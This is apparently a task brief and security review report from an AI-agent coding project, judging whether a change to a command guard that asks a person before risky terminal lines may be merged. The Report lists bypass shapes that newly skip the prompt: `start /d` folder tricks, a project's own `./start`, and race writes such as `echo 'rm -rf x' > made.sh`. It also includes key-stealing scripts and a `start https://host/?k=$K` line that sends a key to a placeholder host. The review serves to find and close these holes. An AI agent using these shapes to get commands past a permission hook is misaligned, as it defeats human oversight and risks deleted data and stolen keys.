# 366: review of brief 356 (seven kept tests; cmd's `start`; the guard's check list)

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard's command reader, and tests whose expected verdict changed
- **Way of working:** turn-based, one turn
- **Runs on:** Sonnet 5.6 (`claude-sonnet-5-6`), high effort, local, own worktree (a different model from the builder's Opus 5.5; Windows paths and Git's bash)
- **Base:** `origin/room/356-seven-kept-tests-that-fail-on-main-g4wc`. The work under review: `git diff 728e4d16e22 origin/room/356-seven-kept-tests-that-fail-on-main-g4wc -- joybot-engine`. It is **not merged**; it is merged only after this review
- **Approach first:** no

## Goal

Say whether brief 356 may be merged. It adds one word (`start`) to `handed._ONLY_RUNS`, changes the expected verdict of five kept tests or lines, adds two small files to a test's folder, and makes the guard's check list a file kept true by a test. Two risks: a line that asked before and goes now, and a test bent to pass. The two questions of the standard, a sentence each.

## Read first

- `docs/process/briefs/356-seven-kept-tests-that-fail-on-main.md` on that branch: brief, Approach, Report
- `docs/decisions/ledger.md`, 31 December 2026 and 1 January 2027
- `docs/process/known-issues.md`, "Seven kept tests fail on `main`"
- `joybot-engine/addon/joybot/handed.py`: `_ONLY_RUNS`, `_handed`, `_handed_on`, `program`, and every place that reads `only_runs`
- `docs/process/briefs/355-review-of-sends-beyond-351.md`, Report: the bar and the way of probing

## In scope

"Report" in this file. Throwaway probe files in your worktree, removed before you finish.

## Not in scope

Changing any code or test. The engine's folders. Holes that are the same on `main` and that this change does not make worse: name them in a line, no more.

## Constraints

- Judge every line at the hook (`engine.tool("terminal", {"command": line})`, with `world`, `engine`, `_stand_343`, `_PLACES`, `_PLACES_AND_A_LOOP` of `test_guard_hooks.py`) or with `handed.reading`; never run a line. Nothing reaches the network.
- **A differential run of old code against new:** the same lines through the code at `728e4d16e22` (from `git show` into a scratch folder outside the repository) and through the branch. At least 10,000 made lines that hold `start` with its switches, a program, a script, an address, a file that a part of the line before or after it writes, joined by `;`, `&&`, `&`, `|` and a new line, in bash, `cmd //c` and PowerShell. Every line that asked and goes now is a finding or is shown to be harmless, by shape.
- Change nothing shared by the whole Windows session or computer. Never read, copy or print the data folder; the tests' made-up world is the only data.
- One test run at a time on this computer: single files. Activate the tools from PowerShell with `. .\activate.ps1`; install nothing. Never push to `main`.

## Threat note

Look hardest for:

- **`start` that does more than run what it hands on:** `start` returns at once, so a program it opened may write a file while the rest of the line runs (`start ./tool.exe; bash made.sh`, `start /b node write.js & build.cmd`); `/wait`, `/d DIR`, a title in quotes that is really the program, a title left out, `start` with only switches.
- **Another `start`:** a file of the project named `start`, `./start`, `start.sh`, `start.cmd` or `start.exe`, which `program()` may read as cmd's own; a function or an alias named `start` on the same line; PowerShell's `start` (`Start-Process`) with `-ArgumentList`, `-Verb`, `-RedirectStandardOutput FILE` (it writes a file).
- **What a person's press opens:** `start AGENTS.md`, `start https://host/?k=$K`, `start "" "\\server\share\x"`, `start file.bat`: the verdict at `728e4d16e22` and now.
- **The seven expectations:** for each, that the new one is what a ruling or an approved brief says (name it), that the person is still asked where the test says so, and that the test would fail if the guard let the line go.
- **`test_guard_files.py`:** a test file that judges a line and is not found: one that loads a module without `part()`, through a helper that is not named `test_*`, or that names the tool by a variable. Try three made-up files. The five tests on record as failing only under load are to be in the note at the top of `guard_files.txt` (two in `test_history_watch.py` and `test_sent_files.py` seem to be missing).

## Skills to load

`agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

"Report" holds, 45 lines at most: the verdict (merge, merge with should-fix, or block: a road that asked before and goes now, or a test bent to pass); each finding with the exact line, the verdict it gets now, the one it got at `728e4d16e22`, and the one it should get, and where; every changed expectation of an existing test, named and judged; how many lines the differential run held and how many flipped each way; what you did not check. Commit only the Report on your own branch and push it.

## Stop and report if

- a secret or a permission is needed
- the code does not import

## Report

**Reviewer:** Sonnet 5.6, high, 1 January 2027, on `4b4b681e704`. **Verdict: BLOCK.** `start` in `_ONLY_RUNS` opens three roads that asked before and go now. The five changed expectations are sound. No test was bent.

"Ask" below is the cannot-read card, "the same command changes X before it runs it", outside any Workspace, in a bare Workspace and in the Bakery; in a Loop's run the same line was **refused**. "Go" is no card in all four. All judged at the hook; nothing was run.

**1. Mend before merge. `start /d DIR` is judged by the wrong folder's file.** `_start` (`handed.py:687-693`) drops `/d DIR`; `_ONLY_RUNS` (`:1691`) now removes the only card. Was ask, now go, should ask:
- `start /d sub run.cmd` (harmless `run.cmd` here; `sub/run.cmd` types another Agent's keys), also `/b /d`, `//d`, `cmd //c …`.
- `start /d sub bash made.sh` (`sub/made.sh` reads the keys, then `rm -rf ..`), `/dsub`, `/d ..`, `/d /tmp/x`.
- PowerShell's same: `powershell -c "start bash made.sh -WorkingDirectory sub"`.
- Reach: an Agent writes a harmless script here and another in `sub` with file tools, or a project carries them, then runs one line.

**2. Mend before merge. A project's own `start` is taken for cmd's.** `program()` (`handed.py:248-255`) strips folder and ending. Was ask, now go, should ask:
- `./start; bash made.sh`, `./start.exe; …`, `start.exe; …`, `start.ps1; …`, `tools/start; …`, `start/gen; …` (any file under a folder `start/`), `bash -c './start'; …`, `./start && ./gradlew build`.
- Reach: `./start` is a common project script; it can rewrite `made.sh`, which then runs unjudged.

**3. Mend before merge. `start` returns at once, so a later write can reach the file first.** Was ask, now go, should ask:
- `start /b bash made.sh; echo 'rm -rf x' > made.sh`, `start bash made.sh && cp a.txt made.sh`, `start run.cmd` + new line + `cp a.txt run.cmd`. With `&` or `|` it still asks. Who wins the race was not measured.

**Proposed mend (not tried):** in `_handed`, `only_runs` only when the word is exactly `start`/`@start` and no `/d` or `-WorkingDirectory` is given; in `reading` (`:2144`), a `start` without `/wait` counts a later write as `&` does. `start site/index.html` ([177]) should still go. A test line per shape above.

**Differential** (`handed.reading`, real old file against new; seed 366; bash, `cmd //c`, PowerShell): 37,620 lines; ask→go **8,077**; go→ask **0**; both ask but name another file 1,514. All 8,077 lost the one card above. By shape:
- 4,918: same verdict as the line without `start` (harmless).
- 2,355: finding 2. 778: finding 1. 26: finding 3.
- **Held places:** none of the 8,077 writes one by its own words (the only write targets are `made.sh` and `run.cmd` in the working folder). Under findings 1 and 2 the file that runs was never read, so what it writes is unknown; the other guard rules do not read `_ONLY_RUNS`.

**Changed expectations** (all five stand; each test fails if the line goes uncarded or is allowed):
- [81] `sqlite3` pipe into `CARDED`: brief 343, send-back 1, point F. [157] made path: brief 350, point 4.
- [121], [122] wrappers in the folder: 343 part 4; a new test keeps the card when `gradlew` is missing.
- Low off: `ls` asks, the `grep -r` walk is refused: ledger, 1 January 2027. Stronger than before.
- `_Untold` to `UnreadPlace`: brief 350; exact type, and the hook asks. Counts (122, 51, 17) and `VERSION` 190 follow.

**A person's press:** `start AGENTS.md` and `start https://host/?k=$K` unchanged; `start "" "\\server\share\x"` goes on both; `start x.bat` asked and now goes as `x.bat` does (`start wipe.bat` still asks on the folder card).

**Should fix:** the note in `guard_files.txt` names 3 of the 5 load-only tests; missing `test_history_watch.py::test_a_call_whose_look_cannot_finish_in_time_is_held_and_a_card_says_so` and `test_sent_files.py::test_no_form_on_any_road_sends_a_refused_file_and_the_rest_arrives`.
**Note:** `test_guard_files.py` misses five made-up shapes (a reader asked directly with no `"terminal"`; `load_addon()` without `part()`; a helper not named `test_*`; `part()` or the tool name by variable). I found no existing file it misses.
**Same as `main`, not made worse:** a switch after the title (`start "" /b keys.bat`) is never read; a `.bat` that types another Agent's keys goes when run by name.

**The other reviewer checks:** scope, patterns, engine (`git diff v0.23.1` empty), secrets and dependencies (none): nothing fails. **The two questions:** [177] is solved, but too widely; the next change is easier for `guard_files.txt`, and the rule needs to sit in `_start`, which knows the switches.
**Not run:** no changed test file to a result (my run was cut off by the host restart), so none of "Done when" for brief 356; `test_guard_hooks.py`; the real app. At the hook, "old" was the new code with `start` taken out of the set (the only code change). `activate.ps1` did its first-run tool install in this worktree; the tree stayed clean. My probe files are out of the worktree.

## Second look

**Verdict: MERGE `1f392d0cde9`,** with two should-fixes. All three findings are shut: my shapes ask in all four places, as on `main`. 126 lines at the hook, the mend against `main` (`0a5a6f549b0`); nothing run.
- **Still allowed, no new power:** what newly goes also goes on `main` without `start` (`run.cmd`, under `sudo`/`nohup`/`bash -c`/`-exec`; `./tools/x.lnk`, `.url`, `.js`, `.vbs`, `.hta`, which are never read).
- A function, alias, `Set-Alias`, `hash -p`, `export PATH`, `env -S`, `$env:PATH=` or `xargs` on the line asks. `PATH` changed off the line (a sourced file, `printf -v`) goes and can run the project's `./start`: the same trust as `cat`, which goes on `main`.
- **Should fix 1 (a finding by the letter):** `start ./setup` asked, now goes; cmd runs `setup.cmd` unread (`./setup` still asks). Not a block: `start setup` and `cmd //c ".\setup"` go on `main`. Mend: plain only for a place ending `.bat`, `.cmd` or a document's (`.html`, `.pdf`, `.txt`); it also closes `.lnk`/`.hta` and keeps [177].
- **Should fix 2 (new cards):** `npm test && start notepad`, `npm run build && start .`, `bash build.sh && start .` go on `main`, now ask "changes … before it runs it", which is untrue. `at_once` (`handed.py:2148`) also counts writes made before the `start`. Mend: count only those from the `start` on.
- **`at_once`:** no leak (a new budget each reading, none left behind); set from a handed-on line too. Its `start-process`/`saps` entries never match (the words are already the target): `Start-Process run.cmd; Copy-Item a.txt run.cmd` goes, as on `main`.
- **Not run:** any test file, a new differential, the real app. Probe files are out of the worktree.

## Verification

Run by the orchestrator on Windows on the joined copy: its tests in the whole add-on suite W3 (16,345 passed; the one failure was a test's folder name, mended, 69 passed alone), types 0, lint 0 errors, our screens 2,695 passed, build 0, the engine's diff empty. Merged 1 January 2027 as `ac214f81f65`, `VERSION` 190. Read and joined; its findings mended before the merge.
